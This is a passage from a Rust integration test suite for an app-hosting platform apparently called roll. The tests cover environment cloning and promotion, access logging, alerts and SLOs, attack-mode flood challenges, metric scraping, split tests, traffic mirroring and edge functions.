    let scope: roll_auth::scope::Scope = serde_json::from_value(json!([{"product": "apps", "resources": "*", "actions": {"read": "allow", "write": "allow"}}])).unwrap();
    let grant = roll_auth::Grant { id: "tok_t".into(), name: "ci".into(), kind: roll_auth::GrantKind::Token, scope: Arc::new(scope), user: None, ask_otherwise: false, consented: false };
    let mut req = Request::builder().uri(format!("{base}/staging/diff?from=production")).body(Body::empty()).unwrap();
    req.extensions_mut().insert(grant);
    req.extensions_mut().insert(roll_auth::Operator);
    let resp = w.api.clone().oneshot(req).await.unwrap();
    let narrowed: Value = serde_json::from_slice(&axum::body::to_bytes(resp.into_body(), 1 << 20).await.unwrap()).unwrap();
    assert_eq!((&narrowed["variables"]["differ"], &narrowed["variables"]["extra"]), (&Value::Null, &json!(["DEBUG"])), "{narrowed}");
    let fields: Vec<&str> = d["settings"].as_array().unwrap().iter().filter_map(|x| x["field"].as_str()).collect();
    assert_eq!(fields, ["run.max_instances", "vitals", "allow_ips", "rate_limit", "headers", "pages.error"], "{d}");
    // Synced: each setting's body, and the variables that can be copied (a sealed one can't).
    for x in d["settings"].as_array().unwrap() {
        let (st, e) = call(&w.api, "PUT", &format!("{base}/staging"), Some(x["put"].clone())).await;
        assert_eq!(st, StatusCode::OK, "{x} {e}");
    }
    let vars = format!("{base}/staging/variables");
    let (st, e) = call(&w.api, "PATCH", &vars, Some(json!({"copy_from": "production", "copy": ["TOKEN"]}))).await;
    assert!(st == StatusCode::BAD_REQUEST && e["error"].as_str().unwrap().contains("sealed"), "{st} {e}");
    assert_eq!(call(&w.api, "PATCH", &vars, Some(json!({"copy_from": "production", "copy": ["API_KEY", "MODE"], "unset": ["DEBUG"]}))).await.0, StatusCode::OK);
    let (_, vals) = call(&w.api, "GET", &format!("{vars}/values"), None).await;
    assert_eq!((&vals["API_KEY"], &vals["MODE"], &vals["DEBUG"]), (&json!("k1"), &json!("live"), &Value::Null), "{vals}");
    let (_, d) = call(&w.api, "GET", &format!("{base}/staging/diff?from=production"), None).await;
    assert_eq!((&d["variables"], &d["settings"]), (&json!({"missing": [{"name": "TOKEN", "sealed": true}], "extra": [], "differ": []}), &json!([])), "{d}");
    assert_eq!(call(&w.api, "GET", &format!("{base}/staging/diff?from=staging"), None).await.0, StatusCode::BAD_REQUEST);
    assert_eq!(call(&w.api, "GET", &format!("{base}/staging/diff?from=nope"), None).await.0, StatusCode::NOT_FOUND);
}

/// A new environment starts with another's variables, and promoting deploys what another
/// environment runs (its image, no pull or build) with the target's own variables.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_environment_is_cloned_and_a_live_image_promoted_to_it() {
    let w = world().await;
    let (svc, d) = image_service(&w, "api", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments");
    let (st, _) = call(&w.api, "PATCH", &format!("{base}/production/variables"), Some(json!({"set": {"API_KEY": "k1"}}))).await;
    assert_eq!(st, StatusCode::OK);
    let (st, env) = call(&w.api, "PUT", &format!("{base}/staging"), Some(json!({"variables_from": "production"}))).await;
    assert_eq!(st, StatusCode::OK, "{env}");
    let (_, vals) = call(&w.api, "GET", &format!("{base}/staging/variables/values"), None).await;
    assert_eq!(vals["API_KEY"], "k1", "{vals}");
    let pulls = Fake::count(&w.fake.counts.pulls);
    // Only what was looked at: a deployment that isn't production's live one is refused.
    let (st, v) = call(&w.api, "POST", &format!("{base}/staging/promote"), Some(json!({"from": "production", "expect": "dep_somethingelse"}))).await;
    assert_eq!(st, StatusCode::CONFLICT, "{v}");
    let (st, p) = call(&w.api, "POST", &format!("{base}/staging/promote"), Some(json!({"from": "production", "expect": d["id"]}))).await;
    assert_eq!(st, StatusCode::ACCEPTED, "{p}");
    let p = settled(&w, &id, "staging", p["id"].as_str().unwrap()).await;
    assert_eq!((p["status"].as_str(), p["trigger"].as_str(), &p["image"]), (Some("active"), Some("promote"), &d["image"]), "{p}");
    assert_eq!(Fake::count(&w.fake.counts.pulls), pulls, "nothing pulled or built");
    assert_eq!(call(&w.api, "POST", &format!("{base}/staging/promote"), Some(json!({"from": "staging"}))).await.0, StatusCode::BAD_REQUEST);
    // Staging's own scale: its next deployment keeps one up, production keeps the service's 0.
    let (st, env) = call(&w.api, "PUT", &format!("{base}/staging"), Some(json!({"run": {"min_instances": 1, "max_instances": 1}}))).await;
    assert_eq!((st, env["run"].clone(), env["needs_deploy"].clone()), (StatusCode::OK, json!({"min_instances": 1, "max_instances": 1}), json!(true)), "{env}");
    assert_eq!(call(&w.api, "PUT", &format!("{base}/staging"), Some(json!({"run": {"start": "sh"}}))).await.0, StatusCode::BAD_REQUEST, "what runs is the service's");
    assert_eq!(call(&w.api, "PUT", &format!("{base}/staging"), Some(json!({"run": {"min_instances": 9}}))).await.0, StatusCode::BAD_REQUEST, "checked against max_instances");
    let up = |w: &World, dep: &Value| w.fake.instances(&id).iter().filter(|(_, d, st)| d == dep && *st == FakeState::Running).count();
    let (_, s2) = call(&w.api, "POST", &format!("{base}/staging/deploys"), Some(json!({}))).await;
    let s2 = settled(&w, &id, "staging", s2["id"].as_str().unwrap()).await;
    let (_, p2) = call(&w.api, "POST", &format!("{base}/production/deploys"), Some(json!({}))).await;
    let p2 = settled(&w, &id, "production", p2["id"].as_str().unwrap()).await;
    for _ in 0..200 {
        if (up(&w, &s2["id"]), up(&w, &p2["id"])) == (1, 0) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_eq!((up(&w, &s2["id"]), up(&w, &p2["id"])), (1, 0), "staging keeps one up, production sleeps");
    let (_, env) = call(&w.api, "PUT", &format!("{base}/staging"), Some(json!({"run": {"min_instances": null, "max_instances": null}}))).await;
    assert_eq!(env["run"], json!({}), "null goes back to the service's");
}

/// Each request through the proxy is an access line (no query string), filterable by status and
/// duration.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn requests_are_access_lines_filtered_by_status() {
    let w = world().await;
    let (svc, _) = image_service(&w, "web", json!({"port": 80, "min_instances": 1})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let host = host(&svc["environments"][0]["url"]);
    assert_eq!(visit(&w, &host, "/ok?token=s3cr3t").await.0, StatusCode::OK);
    for (up, _, _) in w.fake.instances(&id).into_iter().filter(|(_, _, st)| *st == FakeState::Running) {
        w.fake.sicken(&up);
    }
    assert_eq!(visit(&w, &host, "/broken").await.0, StatusCode::INTERNAL_SERVER_ERROR);
    let base = format!("/v1/apps/services/{id}/environments/production/logs?http=1");
    let all = get_until(&w.api, &base, |l| l.as_array().is_some_and(|a| a.len() >= 2)).await;
    let first: Value = serde_json::from_str(all[0]["text"].as_str().unwrap()).unwrap();
    assert_eq!((first["method"].as_str(), first["path"].as_str(), first["status"].as_u64()), (Some("GET"), Some("/ok"), Some(200)), "{first}");
    assert!(!all.to_string().contains("s3cr3t"), "a query string never reaches the log");
    let (_, errors) = call(&w.api, "GET", &format!("{base}&status=5xx"), None).await;
    assert_eq!(errors.as_array().unwrap().len(), 1, "{errors}");
    assert!(errors[0]["text"].as_str().unwrap().contains("/broken"));
    let (_, slow) = call(&w.api, "GET", &format!("{base}&min_ms=60000"), None).await;
    assert_eq!(slow, json!([]));
    // What roll turns away itself is in the log too (why, who asked, what host), and metered.
    let env = format!("/v1/apps/services/{id}/environments/production");
    assert_eq!(call(&w.api, "PUT", &env, Some(json!({"firewall": [{"action": "deny", "path": "/admin"}]}))).await.0, StatusCode::OK);
    let req = Request::builder().uri("/admin").header("host", host.as_str()).header("user-agent", "scanner/1.0").body(Body::empty()).unwrap();
    assert_eq!(w.public.clone().oneshot(req).await.unwrap().status(), StatusCode::FORBIDDEN);
    let denied = get_until(&w.api, &format!("{base}&by=firewall"), |l| l.as_array().is_some_and(|a| !a.is_empty())).await;
    let line: Value = serde_json::from_str(denied[0]["text"].as_str().unwrap()).unwrap();
    assert_eq!((line["by"].as_str(), line["status"].as_u64(), line["ua"].as_str(), line["host"].as_str()), (Some("firewall"), Some(403), Some("scanner/1.0"), Some(host.as_str())), "{line}");
    assert_eq!(call(&w.api, "GET", &format!("{base}&by=any"), None).await.1.as_array().unwrap().len(), 1, "the app's own answers have no `by`");
    // Metered as they're counted: read until all three are.
    let sum = |m: &Value| m["requests"].as_array().map_or(0.0, |a| a.iter().filter_map(|v| v.as_f64()).sum::<f64>());
    let m = get_until(&w.api, &format!("{env}/metrics?minutes=5"), |m| sum(m) >= 3.0).await;
    assert_eq!(sum(&m), 3.0, "{m}");
}

/// Right-sizing advice (Cloud Run's recommender): memory near its limit is one to raise, a warm
/// instance idle most of the week one to let sleep (with the month's saving), each with the body
/// that acts on it; nothing before there's an hour to read.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_environments_week_says_what_to_change() {
    let w = world().await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80, "min_instances": 1, "memory_mb": 512})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let env = format!("/v1/apps/services/{id}/environments/production");
    assert_eq!(call(&w.api, "GET", &format!("{env}/advice"), None).await.1["advice"], json!([]), "nothing to read yet");
    let now = code_sql::now_ms() / 60_000;
    let minute = |m: i64, requests: i64| apps_control::store::MinuteRow { minute: m, requests, instances: 1, memory_bytes: 470 << 20, cpu: 1.0, ..Default::default() };
    w.apps.store.put_minutes(&id, "production", &(1..=180).map(|i| minute(now - i, if i % 20 == 0 { 3 } else { 0 })).collect::<Vec<_>>()).unwrap();
    let (st, a) = call(&w.api, "GET", &format!("{env}/advice"), None).await;
    let kinds: Vec<&str> = a["advice"].as_array().unwrap().iter().map(|x| x["kind"].as_str().unwrap()).collect();
    assert_eq!((st, kinds.clone()), (StatusCode::OK, vec!["memory", "min_instances"]), "{a}");
    assert_eq!(a["advice"][0]["set"], json!({"run": {"memory_mb": 768}}), "{a}");
    assert!(a["advice"][1]["saving_usd_month"].as_f64() > Some(0.0), "{a}");
    // Its body acts on it.
    assert_eq!(call(&w.api, "PUT", &env, Some(a["advice"][1]["set"].clone())).await.0, StatusCode::OK);
    assert_eq!(call(&w.api, "GET", &env, None).await.1["run"]["min_instances"], 0);
}

/// Attack mode: on by itself once a minute's requests reach its threshold (said as
/// `attack.mode`), every visitor without a pass then gets the challenge page while a rule that
/// denies still denies; on and off by hand with `challenge_until`.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_flood_turns_attack_mode_on_until_it_ends() {
    let w = world().await;
    let (svc, _) = image_service(&w, "shop", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/production");
    let h = host(&call(&w.api, "GET", &base, None).await.1["url"]);
    let get = |path: &'static str| {
        let (public, h) = (w.public.clone(), h.clone());
        async move { public.oneshot(Request::get(path).header("host", h.as_str()).body(Body::empty()).unwrap()).await.unwrap().status() }
    };
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"attack_mode": {"per_minute": 5}}))).await.0, StatusCode::BAD_REQUEST, "at least 10 a minute");
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"challenge_until": code_sql::now_ms() + 48 * 3_600_000}))).await.0, StatusCode::BAD_REQUEST, "a day ahead at most");
    let (st, e) = call(&w.api, "PUT", &base, Some(json!({"attack_mode": {"per_minute": 100, "minutes": 10}, "firewall": [{"action": "deny", "path": "/admin/*"}]}))).await;
    assert_eq!((st, &e["attack_mode"]), (StatusCode::OK, &json!({"per_minute": 100, "minutes": 10})), "{e}");
    assert_eq!(get("/").await, StatusCode::OK, "off until a flood");
    // A minute of 150 requests: on by itself, for ten minutes.
    let now = code_sql::now_ms() / 60_000;
    w.apps.store.put_minutes(&id, "production", &[apps_control::store::MinuteRow { minute: now - 1, requests: 150, instances: 1, ..Default::default() }]).unwrap();
    w.apps.judge_alerts(&w.apps.live(&id, "production")).await;
    let e = call(&w.api, "GET", &base, None).await.1;
    let until = e["challenge_until"].as_i64().unwrap_or_else(|| panic!("{e}"));
    assert!((until - code_sql::now_ms() - 600_000).abs() < 60_000, "{e}");
    let said = call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1;
    assert!(said["events"].as_array().unwrap().iter().any(|x| x["kind"] == "attack.mode" && x["data"]["requests"] == 150), "{said}");
    assert_eq!(get("/").await, StatusCode::FORBIDDEN, "the challenge page");
    assert_eq!(get("/admin/x").await, StatusCode::FORBIDDEN, "a deny still denies");
    // Ended by hand.
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"challenge_until": null}))).await.0, StatusCode::OK);
    assert_eq!(get("/").await, StatusCode::OK);
    assert!(call(&w.api, "GET", &base, None).await.1.get("challenge_until").is_none());
}

/// The alerts: five minutes of 5xx answers past the alert's share are one `alert.errors` event,
/// CPU past its alert `alert.cpu`, one of the app's own gauges past its threshold for its minutes
/// running `alert.metric` naming it, one route's 5xx share `alert.route` naming the route; more of
/// the same make no other until each clears, said once. Traffic gone where the same hour of the
/// weeks before had plenty is `alert.anomaly` (Vercel's anomaly alerts); with no past, nothing.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_5xx_rate_past_the_alert_is_an_event_once() {
    use apps_control::store::MinuteRow;
    let w = world().await;
    let routes = json!([{"route": "/checkout/42", "method": "post", "error_pct": 20}]);
    let alerts = json!({"error_pct": 10, "cpu_pct": 80, "metrics": [{"name": "queue_depth", "above": 3, "minutes": 2}], "routes": routes, "anomaly": true});
    let (svc, _) = image_service(&w, "api", json!({"port": 80, "cpu": 0.5, "alerts": alerts})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let live = w.apps.live(&id, "production");
    // The live deployment's template can be a moment behind on a loaded machine.
    for _ in 0..400 {
        if live.template().is_some() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(5)).await;
    }
    let judge = || async {
        for _ in 0..3 {
            w.apps.judge_alerts(&live).await;
        }
    };
    let events = || async { call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1["events"].as_array().unwrap().clone() };
    let of = |ev: &[Value], kind: &str| ev.iter().filter(|e| e["kind"] == kind).map(|e| e["data"].clone()).collect::<Vec<_>>();
    // 27 CPU seconds a minute of one instance's 0.5 vCPU: 90%. Written a minute past now too, so
    // judged in this minute or the next, the last five finished minutes are the same five.
    let minutes = |errors: i64, cpu: f64| {
        let now = code_sql::now_ms() / 60_000;
        let rows: Vec<_> = (-1..=6).map(|i| MinuteRow { minute: now - i, requests: 100, errors, instances: 1, cpu, memory_bytes: 64 << 20, ..Default::default() }).collect();
        w.apps.store.put_minutes(&id, "production", &rows).unwrap();
    };
    let access = w.apps.logs.sink(format!("http:{id}/production"), apps_control::logs::Stream::Http);
    let checkout = |status: u16| access.line(json!({"method": "POST", "path": "/checkout/7", "status": status, "ms": 40}).to_string());
    // Its gauge as its metrics endpoint or OTLP writes it: the newest point of each series counts.
    let gauges = w.apps.logs.sink(format!("metric:{id}/production"), apps_control::logs::Stream::System);
    let t = code_sql::now_ms() as u64 * 1_000_000;
    let point = |value: f64, time: u64| json!({"name": "queue_depth", "kind": "gauge", "unit": "", "time": time, "value": value, "counter": false, "attrs": []}).to_string();
    minutes(20, 27.0);
    // 10 of 30 checkouts fail.
    for i in 0..30 {
        checkout(if i % 3 == 0 { 500 } else { 200 });
    }
    gauges.line(point(5.0, t));
    judge().await;
    let ev = events().await;
    assert_eq!(of(&ev, "alert.errors").iter().map(|d| (d["value"].as_i64(), d["threshold"].as_i64())).collect::<Vec<_>>(), [(Some(20), Some(10))], "{ev:?}");
    assert_eq!(of(&ev, "alert.cpu").iter().map(|d| (d["value"].as_f64(), d["threshold"].as_i64())).collect::<Vec<_>>(), [(Some(90.0), Some(80))], "{ev:?}");
    assert_eq!(of(&ev, "alert.metric").iter().map(|d| (d["metric"].clone(), d["above"].clone(), d["value"].clone())).collect::<Vec<_>>(), [(json!("queue_depth"), json!(3.0), json!(5.0))], "{ev:?}");
    assert_eq!(of(&ev, "alert.route"), [json!({"route": "/checkout/:id", "method": "POST", "kind": "errors", "value": 33, "threshold": 20, "requests": 30})], "{ev:?}");
    // Memory stayed low, no latency alert is set, and there's no past to call traffic unusual.
    for kind in ["alert.memory", "alert.latency", "alert.anomaly"] {
        assert!(of(&ev, kind).is_empty(), "{kind}: {ev:?}");
    }
    // Clean minutes, good checkouts and a newer point under the threshold: each clears once,
    // naming itself.
    minutes(0, 1.0);
    for _ in 0..100 {
        checkout(200);
    }
    gauges.line(point(0.0, t + 1_000_000));
    judge().await;
    let resolved = of(&events().await, "alert.resolved");
    assert_eq!(resolved.len(), 4, "{resolved:?}");
    for r in [json!({"alert": "alert.errors"}), json!({"alert": "alert.cpu"}), json!({"alert": "alert.metric", "metric": "queue_depth"}), json!({"alert": "alert.route", "route": "/checkout/:id", "method": "POST", "kind": "errors"})] {
        assert!(resolved.contains(&r), "{r}: {resolved:?}");
    }
    // This hour of the week had ten thousand requests in each of the last four weeks (past a week,
    // minutes are hours, as the hourly pass rolls them up): the last hour's few hundred is traffic gone.
    let now = code_sql::now_ms() / 60_000;
    for k in 1..=4 {
        let hour = now / 60 - k * 168;
        w.apps.store.put_minutes(&id, "production", &(0..10).map(|j| MinuteRow { minute: hour * 60 + j, requests: 1000, instances: 1, ..Default::default() }).collect::<Vec<_>>()).unwrap();
    }
    w.apps.store.prune_metrics(now - 7 * 24 * 60).unwrap();
    judge().await;
    let fired = of(&events().await, "alert.anomaly");
    assert!(fired.len() == 1 && fired[0]["kind"] == "traffic" && fired[0]["usual"] == 10000.0, "{fired:?}");
    // Usual traffic again: resolved.
    let now = code_sql::now_ms() / 60_000;
    w.apps.store.put_minutes(&id, "production", &(1..=60).map(|i| MinuteRow { minute: now - i, requests: 100, instances: 1, ..Default::default() }).collect::<Vec<_>>()).unwrap();
    judge().await;
    assert!(of(&events().await, "alert.resolved").iter().any(|d| d["alert"] == "alert.anomaly"));
}

/// An objective (Cloud Monitoring's SLOs): its budget over its window on `…/slo`, and a burn
/// 14.4 times as fast as it lasts over an hour and its last five minutes is `alert.slo` once,
/// resolved when it slows. One route's own objective (`slo.routes`) is judged on that route's
/// minutes: its burn is `alert.slo` naming the route while the service's own objective holds.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_slo_shows_its_budget_and_a_fast_burn_alerts() {
    use apps_control::store::MinuteRow;
    let w = world().await;
    let slo = json!({"objective": 99.0, "window_days": 7, "routes": [{"route": "/checkout/42", "method": "post", "objective": 99.9}]});
    let (svc, _) = image_service(&w, "api", json!({"port": 80, "alerts": {"error_pct": 0}, "slo": slo})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let env = format!("/v1/apps/services/{id}/environments/production");
    assert_eq!(call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"slo": {"objective": 50}}}))).await.0, StatusCode::BAD_REQUEST);
    let live = w.apps.live(&id, "production");
    // The live deployment's template can be a moment behind on a loaded machine.
    for _ in 0..400 {
        if live.template().is_some() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(5)).await;
    }
    let judge = || async {
        w.apps.judge_alerts(&live).await;
        w.apps.judge_alerts(&live).await;
    };
    let slo_events = || async {
        let ev = call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1;
        ev["events"].as_array().unwrap().iter().filter(|e| e["kind"] == "alert.slo" || e["data"]["alert"] == "alert.slo").cloned().collect::<Vec<_>>()
    };
    // An hour's minutes, and one past now: judged in this minute or the next, the hour is the same.
    let hour = |errors: i64| {
        let now = code_sql::now_ms() / 60_000;
        (-1..=60).map(|i| MinuteRow { minute: now - i, requests: 100, errors, instances: 1, memory_bytes: 64 << 20, ..Default::default() }).collect::<Vec<_>>()
    };
    // 2% of its checkouts failed every minute of the last hour (the service has no minutes yet):
    // 20 times as fast as a 99.9% objective's budget lasts.
    let checkouts: Vec<_> = hour(2).into_iter().map(|m| ("POST /checkout/:id".to_string(), m)).collect();
    w.apps.store.put_route_minutes(&id, "production", &checkouts).unwrap();
    judge().await;
    let fired = slo_events().await;
    assert_eq!(fired.len(), 1, "{fired:?}");
    assert_eq!(fired[0]["data"], json!({"indicator": "availability", "burn_rate": 20.0, "window": "1h", "objective": 99.9, "route": "/checkout/:id", "method": "POST"}));
    let (_, r) = call(&w.api, "GET", &format!("{env}/slo"), None).await;
    assert!(r["burning"].is_null(), "the service's own objective holds: {r}");
    assert!(r["routes"][0]["availability"]["bad"].as_i64() >= Some(120) && r["routes"][0]["burning"]["window"] == "1h", "{r}");
    // The service's own: an hour at 20% errors where 1% may fail.
    let service = || async { slo_events().await.into_iter().filter(|e| e["data"]["route"].is_null()).map(|e| e["kind"].as_str().unwrap().to_string()).collect::<Vec<_>>() };
    w.apps.store.put_minutes(&id, "production", &hour(20)).unwrap();
    judge().await;
    assert_eq!(service().await, ["alert.slo"]);
    let (_, r) = call(&w.api, "GET", &format!("{env}/slo"), None).await;
    assert_eq!((r["availability"]["sli"].as_f64(), r["burning"]["window"].as_str(), r["latency"].clone()), (Some(80.0), Some("1h"), Value::Null), "{r}");
    assert!(r["availability"]["budget_left"].as_f64().unwrap() < -18.0, "spent many times over: {r}");
    // It slowed: resolved once.
    w.apps.store.put_minutes(&id, "production", &hour(0)).unwrap();
    judge().await;
    assert_eq!(service().await, ["alert.slo", "alert.resolved"]);
    assert_eq!(call(&w.api, "GET", &format!("{env}/slo"), None).await.1["burning"], Value::Null);
}

/// The app's own metrics: its Prometheus endpoint (Fly's `[metrics]`) scraped on each running
/// instance, its counters and gauges on `…/app-metrics` with the instance named, as an SDK's would
/// be; each minute, the lines of its output matching a pattern (Cloud Logging's log-based metrics)
/// a gauge beside them; and its output saying a pattern often enough in five minutes one
/// `alert.log` event (roll's own lines don't count).
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_apps_prometheus_endpoint_is_scraped() {
    use apps_control::logs::Stream;
    let w = world().await;
    let log_metrics = json!([{"name": "payments_failed", "pattern": "\"Payment failed\" -fraud OR declined"}]);
    let run = json!({"port": 80, "min_instances": 1, "metrics": {}, "log_metrics": log_metrics, "alerts": {"log_match": "panic", "log_count": 2}});
    let (svc, _) = image_service(&w, "api", run).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let env = format!("/v1/apps/services/{id}/environments/production");
    assert_eq!(call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"metrics": {"path": "metrics"}}}))).await.0, StatusCode::BAD_REQUEST);
    let live = w.apps.live(&id, "production");
    // The live deployment's template can be a moment behind on a loaded machine.
    for _ in 0..400 {
        if live.template().is_some() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(5)).await;
    }
    let key = format!("env:{id}/production");
    let out = w.apps.logs.sink(key.clone(), Stream::Stdout);
    // The Logs tab's search: a phrase without a word, or another word.
    for line in ["payment failed: card declined", "PAYMENT FAILED: timeout", "payment ok", "payment failed: fraud", "refund declined", "thread main PANICKED at boom"] {
        out.line(line);
    }
    w.apps.logs.sink(key.clone(), Stream::System).line("roll says panic too");
    let log_alerts = || async { call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1["events"].as_array().unwrap().iter().filter(|e| e["kind"] == "alert.log").cloned().collect::<Vec<_>>() };
    w.apps.judge_alerts(&live).await;
    assert!(log_alerts().await.is_empty(), "one of its own lines, and roll's doesn't count");
    w.apps.logs.sink(key.clone(), Stream::Stderr).line("panic again");
    w.apps.judge_alerts(&live).await;
    w.apps.judge_alerts(&live).await;
    let fired = log_alerts().await;
    assert_eq!(fired.len(), 1, "once while it lasts: {fired:?}");
    assert_eq!((fired[0]["data"]["count"].as_u64(), fired[0]["data"]["pattern"].as_str()), (Some(2), Some("panic")));
    let mut series = Value::Null;
    for _ in 0..400 {
        w.apps.scrape_pass();
        tokio::time::sleep(Duration::from_millis(10)).await;
        series = call(&w.api, "GET", &format!("{env}/app-metrics?minutes=5"), None).await.1["series"].clone();
        if series.as_array().is_some_and(|a| a.len() >= 3) {
            break;
        }
    }
    let names: std::collections::BTreeSet<&str> = series.as_array().unwrap().iter().map(|s| s["name"].as_str().unwrap()).collect();
    assert_eq!(names, ["fake_queue_depth", "fake_requests_total", "payments_failed"].into(), "{series}");
    let of = |name: &str| series.as_array().unwrap().iter().find(|s| s["name"] == name).unwrap().clone();
    let gauge = of("fake_queue_depth");
    assert_eq!((gauge["shows"].as_str(), gauge["points"][0][1].as_f64()), (Some("value"), Some(3.0)), "{gauge}");
    assert!(gauge["attrs"].as_array().unwrap().iter().any(|a| a["key"] == "instance"), "{gauge}");
    let failed = of("payments_failed");
    assert_eq!((failed["shows"].as_str(), failed["points"][0][1].as_f64()), (Some("value"), Some(3.0)), "{failed}");
}

/// A split test (Netlify's): a share of production's visitors, kept by their bucket cookie, are
/// served by another environment of the service; the rest by production. A mirror copies
/// requests to it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_split_test_serves_its_share_from_another_environment() {
    let w = world().await;
    let (svc, d) = image_service(&w, "web", json!({"port": 80, "min_instances": 1})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let h = host(&svc["environments"][0]["url"]);
    let base = format!("/v1/apps/services/{id}/environments");
    call(&w.api, "PUT", &format!("{base}/beta"), Some(json!({}))).await;
    let (_, p) = call(&w.api, "POST", &format!("{base}/beta/promote"), Some(json!({"from": "production", "expect": d["id"]}))).await;
    let beta = settled(&w, &id, "beta", p["id"].as_str().unwrap()).await["id"].as_str().unwrap().to_string();
    for bad in [json!({"environment": "beta", "percent": 0}), json!({"environment": "production", "percent": 10}), json!({"environment": "nope", "percent": 10})] {
        assert_eq!(call(&w.api, "PUT", &format!("{base}/production"), Some(json!({"split": bad}))).await.0, StatusCode::BAD_REQUEST, "{bad}");
    }
    let (st, env) = call(&w.api, "PUT", &format!("{base}/production"), Some(json!({"split": {"environment": "beta", "percent": 30}}))).await;
    assert_eq!((st, env["split"]["percent"].as_u64()), (StatusCode::OK, Some(30)), "{env}");
    let visit = |cookie: Option<&'static str>| {
        let mut r = Request::builder().uri("/").header("host", h.clone());
        if let Some(c) = cookie {
            r = r.header("cookie", c);
        }
        let public = w.public.clone();
        async move {
            let resp = public.oneshot(r.body(Body::empty()).unwrap()).await.unwrap();
            let set = resp.headers().get_all("set-cookie").iter().filter_map(|v| v.to_str().ok()).any(|c| c.starts_with("roll_bucket="));
            let b: Value = serde_json::from_slice(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap_or(Value::Null);
            (b["deployment"].as_str().unwrap_or("").to_string(), set)
        }
    };
    assert_eq!(visit(Some("roll_bucket=90")).await, (beta.clone(), false), "the top 30 buckets are beta's");
    assert_eq!(visit(Some("roll_bucket=10")).await.0, d["id"].as_str().unwrap(), "the rest production's");
    assert!(visit(None).await.1, "a new visitor gets a bucket to keep");
    call(&w.api, "PUT", &format!("{base}/production"), Some(json!({"split": null}))).await;
    assert_eq!(visit(Some("roll_bucket=90")).await.0, d["id"].as_str().unwrap(), "no split: production answers all");
    // Traffic mirroring (Envoy's): a copy of bodiless requests goes to beta, in its own access log,
    // while the visitor gets production's answer; a POST is never copied.
    assert_eq!(call(&w.api, "PUT", &format!("{base}/production"), Some(json!({"mirror": {"environment": "production", "percent": 100}}))).await.0, StatusCode::BAD_REQUEST);
    let (st, env) = call(&w.api, "PUT", &format!("{base}/production"), Some(json!({"mirror": {"environment": "beta", "percent": 100}}))).await;
    assert_eq!((st, env["mirror"]["environment"].as_str()), (StatusCode::OK, Some("beta")), "{env}");
    let send = |method: &'static str, path: &'static str| {
        let public = w.public.clone();
        let req = Request::builder().method(method).uri(path).header("host", h.clone()).body(Body::empty()).unwrap();
        async move {
            let resp = public.oneshot(req).await.unwrap();
            let b: Value = serde_json::from_slice(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap_or(Value::Null);
            b["deployment"].as_str().unwrap_or("").to_string()
        }
    };
    assert_eq!(send("GET", "/mirrored").await, d["id"].as_str().unwrap(), "the visitor gets production's");
    send("POST", "/posted").await;
    let mut beta = Vec::new();
    for _ in 0..200 {
        beta = w.apps.logs.follow(&format!("http:{id}/beta"), 50).0.into_iter().map(|l| l.text).collect::<Vec<_>>();
        if beta.iter().any(|l| l.contains("/mirrored")) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert!(beta.iter().any(|l| l.contains("/mirrored")) && !beta.iter().any(|l| l.contains("/posted")), "{beta:?}");
}

/// Edge functions (Netlify's, Vercel's middleware), a static site's and a server's: a request on
/// one's path goes to the functions service as `/.roll/edge/<name>`, the visitor's path and a signed
/// `context.next()` address with it; that address answers the site's own files (no edge function
/// again), and nothing unsigned does. Other paths are the files as ever.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_edge_function_runs_before_a_site_or_a_service() {
    let w = world().await;
    let (_, site) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "shop", "source": {"kind": "upload"} }))).await;
    let id = site["id"].as_str().unwrap().to_string();
    let tree = tempfile::tempdir().unwrap();
    std::fs::write(tree.path().join("index.html"), "<h1>hi</h1>").unwrap();
    std::fs::create_dir_all(tree.path().join("netlify/edge-functions")).unwrap();
    std::fs::write(tree.path().join("netlify/edge-functions/auth.ts"), "export default (req, ctx) => ctx.next();\nexport const config = { path: \"/admin/*\" };\n").unwrap();
    let mut bundle = Vec::new();
    roll_fetch::pack(&mut bundle, &Default::default(), Some(tree.path()), roll_fetch::Limits::default()).unwrap();
    let req = Request::post(format!("/v1/apps/services/{id}/environments/production/deploys")).header("content-type", "application/gzip").body(Body::from(bundle)).unwrap();
    let d: Value = serde_json::from_slice(&w.api.clone().oneshot(req).await.unwrap().into_body().collect().await.unwrap().to_bytes()).unwrap();
    let d = settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
